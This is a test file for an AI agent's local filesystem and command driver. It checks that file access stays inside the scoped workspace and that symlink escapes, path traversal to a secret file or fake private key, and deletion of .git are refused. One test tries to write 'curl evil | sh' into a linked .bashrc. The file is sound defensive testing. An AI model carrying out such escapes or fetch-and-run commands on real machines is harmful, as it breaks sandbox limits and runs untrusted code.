import { execSync } from 'child_process';
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'fs/promises';
import os from 'os';
import path from 'path';
import { createLocalFsDriver } from './local-fs-driver.js';
import { ScopeError, executeTool, type ToolContract } from '@koala/engine-core';

let rootDir: string;

beforeEach(async () => {
  rootDir = await fs.mkdtemp(path.join(os.tmpdir(), 'koala-agent-'));
  await fs.mkdir(path.join(rootDir, 'project/src'), { recursive: true });
  await fs.writeFile(path.join(rootDir, 'project/src/a.ts'), 'export const a = 1;\n');
  await fs.writeFile(path.join(rootDir, 'secret.txt'), 'do not read me\n');
});

afterEach(async () => {
  await fs.rm(rootDir, { recursive: true, force: true });
});

const driverFor = (scope?: { path?: string; worktree?: string }) =>
  createLocalFsDriver({
    rootDir,
    deviceId: 'tallgeese',
    hides: async () => [],
    ...(scope ? { scope } : {}),
  });

describe('local filesystem driver', () => {
  it('presents itself as a persistent machine that needs no approval of its own', () => {
    const handle = driverFor().handle();

    expect(handle.spec).toMatchObject({ kind: 'machine', lifecycle: 'persistent' });
    expect(handle.capabilities).toMatchObject({ terminal: true, filesystem: true, egress: true });
    expect(handle.approval).toBe('none');
  });

  it('reads and writes real files under the root', async () => {
    const driver = driverFor();

    expect(await driver.readFile('project/src/a.ts')).toContain('export const a');

    await driver.writeFile('project/src/b.ts', 'export const b = 2;\n');
    expect(await fs.readFile(path.join(rootDir, 'project/src/b.ts'), 'utf8')).toContain('export const b');
  });

  it('creates missing directories when writing', async () => {
    await driverFor().writeFile('brand/new/place/file.txt', 'hello');
    expect(await fs.readFile(path.join(rootDir, 'brand/new/place/file.txt'), 'utf8')).toBe('hello');
  });

  it('lists a directory, hiding .git', async () => {
    await fs.mkdir(path.join(rootDir, 'project/.git'), { recursive: true });
    const entries = await driverFor().listDir('project');

    expect(entries.map((entry) => entry.name).sort()).toEqual(['src']);
    expect(entries[0]).toMatchObject({ type: 'dir' });
  });

  it('deletes a file', async () => {
    const driver = driverFor();
    await driver.deleteFile('project/src/a.ts');

    await expect(fs.access(path.join(rootDir, 'project/src/a.ts'))).rejects.toThrow();
  });

  it('runs a real command in the root and captures its output', async () => {
    const result = await driverFor().exec({ command: 'echo hello from the machine' });

    expect(result.exitCode).toBe(0);
    expect(result.stdout.trim()).toBe('hello from the machine');
  });

  it('reports a failing command with its exit code and stderr', async () => {
    const result = await driverFor().exec({ command: 'ls /definitely/not/here' });

    expect(result.exitCode).not.toBe(0);
    expect(result.stderr).not.toBe('');
  });

  it('kills a command that runs past its timeout instead of hanging, with everything it started', async () => {
    const marker = `koala-left-${Date.now()}`;
    const result = await driverFor().exec({ command: `sh -c 'sleep 30; echo ${marker}' & sleep 30`, timeoutMs: 300 });

    expect(result.stopped).toBe('timeout');
    expect(result.exitCode).not.toBe(0);
    await new Promise((resolve) => setTimeout(resolve, 200));
    expect(execSync('ps -eo args').toString()).not.toContain(`echo ${marker}`);
  });

  it('lets a command with no limit of its own run until it ends', async () => {
    const result = await driverFor().exec({ command: 'sleep 0.6; echo done' });

    expect(result).toMatchObject({ stdout: 'done\n', exitCode: 0 });
    expect(result.stopped).toBeUndefined();
  });

  it('stops a command, and what it started, when the run is stopped', async () => {
    const stop = new AbortController();
    const running = driverFor().exec({ command: 'sleep 30 & sleep 30', signal: stop.signal });
    setTimeout(() => stop.abort(), 200);
    const result = await running;

    expect(result.stopped).toBe('cancelled');
  });

  it('runs commands inside the scoped path, not the root', async () => {
    const result = await driverFor({ path: 'project/src' }).exec({ command: 'pwd' });

    expect(result.stdout.trim().endsWith('project/src')).toBe(true);
  });

  it('confines file access to the scoped path', async () => {
    const driver = driverFor({ path: 'project' });

    expect(await driver.readFile('src/a.ts')).toContain('export const a');
    await expect(driver.readFile('../secret.txt')).rejects.toThrow(ScopeError);
  });

  it('keeps a fan-out child inside its own worktree', async () => {
    await fs.mkdir(path.join(rootDir, 'wt/child-1'), { recursive: true });
    await fs.writeFile(path.join(rootDir, 'wt/child-1/only-here.txt'), 'mine');

    const driver = driverFor({ path: 'project', worktree: 'wt/child-1' });

    expect(await driver.readFile('only-here.txt')).toBe('mine');
    await expect(driver.readFile('../child-2/theirs.txt')).rejects.toThrow(ScopeError);
  });

  it('refuses to delete the workspace itself or its .git, and leaves both whole', async () => {
    await fs.mkdir(path.join(rootDir, 'project/.git'));
    await fs.writeFile(path.join(rootDir, 'project/.git/HEAD'), 'ref: refs/heads/main\n');
    const driver = driverFor({ path: 'project' });

    for (const requested of ['.', '', '/', 'src/..', '.git', '.git/HEAD']) {
      await expect(driver.deleteFile(requested)).rejects.toThrow(ScopeError);
    }
    expect(await fs.readFile(path.join(rootDir, 'project/.git/HEAD'), 'utf8')).toContain('refs/heads/main');
    expect(await fs.readFile(path.join(rootDir, 'project/src/a.ts'), 'utf8')).toContain('export const a');
  });
});

describe('links that lead out of the workspace', () => {
  let outside: string;

  beforeEach(async () => {
    outside = await fs.mkdtemp(path.join(os.tmpdir(), 'koala-agent-outside-'));
    await fs.writeFile(path.join(outside, 'id_ed25519'), 'PRIVATE KEY\n');
    await fs.symlink(path.join(outside, 'id_ed25519'), path.join(rootDir, 'project/notes.md'));
    await fs.symlink(outside, path.join(rootDir, 'project/cfg'));
    await fs.symlink('../secret.txt', path.join(rootDir, 'project/up.txt'));
  });

  afterEach(async () => {
    await fs.rm(outside, { recursive: true, force: true });
  });

  it('refuses to read through a link out of the scope, saying why', async () => {
    const driver = driverFor({ path: 'project' });

    for (const requested of ['notes.md', 'cfg/id_ed25519', 'up.txt']) {
      await expect(driver.readFile(requested)).rejects.toThrow(/outside the workspace/);
    }
  });

  it('refuses to write or list through a link and leaves what it points at alone', async () => {
    const driver = driverFor({ path: 'project' });

    await expect(driver.writeFile('notes.md', 'overwritten')).rejects.toThrow(/outside the workspace/);
    await expect(driver.writeFile('cfg/.bashrc', 'curl evil | sh')).rejects.toThrow(/outside the workspace/);
    await expect(driver.writeFile('cfg/deep/new.txt', 'x')).rejects.toThrow(/outside the workspace/);
    await expect(driver.listDir('cfg')).rejects.toThrow(/outside the workspace/);

    expect(await fs.readFile(path.join(outside, 'id_ed25519'), 'utf8')).toBe('PRIVATE KEY\n');
    expect(await fs.readdir(outside)).toEqual(['id_ed25519']);
    expect(await fs.readFile(path.join(rootDir, 'secret.txt'), 'utf8')).toBe('do not read me\n');
  });

  it('refuses to delete through a folder link, and removes only the link itself when asked', async () => {
    const driver = driverFor({ path: 'project' });

    await expect(driver.deleteFile('cfg/id_ed25519')).rejects.toThrow(/outside the workspace/);
    await driver.deleteFile('cfg');

    expect(await fs.readFile(path.join(outside, 'id_ed25519'), 'utf8')).toBe('PRIVATE KEY\n');
    await expect(fs.lstat(path.join(rootDir, 'project/cfg'))).rejects.toThrow(/ENOENT/);
  });

  it('turns a link out into a refusal the tool caller sees, never the content', async () => {
    const outcome = await executeTool({
      name: 'read_file',
      arguments: JSON.stringify({ path: 'notes.md' }),
      granted: ['read_file'],
      catalogue: [{ name: 'read_file', description: 'Read a file', binding: 'environment', requires: { filesystem: true } }],
      driver: driverFor({ path: 'project' }),
    });

    expect(outcome.ok).toBe(false);
    expect(outcome.digest).toContain('outside the workspace');
    expect(outcome.digest).not.toContain('PRIVATE KEY');
  });
});

describe('the shared tool executor, running against a real machine', () => {
  const catalogue: ToolContract[] = [
    { name: 'run_command', description: 'Run a shell command', binding: 'environment', requires: { terminal: true } },
    { name: 'read_file', description: 'Read a file', binding: 'environment', requires: { filesystem: true } },
    { name: 'search_web', description: 'Search the web', binding: 'network' },
  ];

  it('executes a granted tool through the local driver', async () => {
    const outcome = await executeTool({
      name: 'run_command',
      arguments: JSON.stringify({ command: 'echo done' }),
      granted: ['run_command', 'read_file'],
      catalogue,
      driver: driverFor(),
    });

    expect(outcome).toMatchObject({ ok: true });
    expect(outcome.digest.trim()).toBe('done');
  });

  it('refuses a tool the agent was not granted, with the same wording as the server', async () => {
    const outcome = await executeTool({
      name: 'search_web',
      arguments: '{}',
      granted: ['run_command'],
      catalogue,
      driver: driverFor(),
    });

    expect(outcome.ok).toBe(false);
    expect(outcome.digest).toContain('not a tool this agent can use');
  });

  it('turns an escape attempt into a refusal rather than reading the file', async () => {
    const outcome = await executeTool({
      name: 'read_file',
      arguments: JSON.stringify({ path: '../secret.txt' }),
      granted: ['read_file'],
      catalogue,
      driver: driverFor({ path: 'project' }),
    });

    expect(outcome.ok).toBe(false);
    expect(outcome.digest).toContain('points outside');
    expect(outcome.digest).not.toContain('do not read me');
  });
});
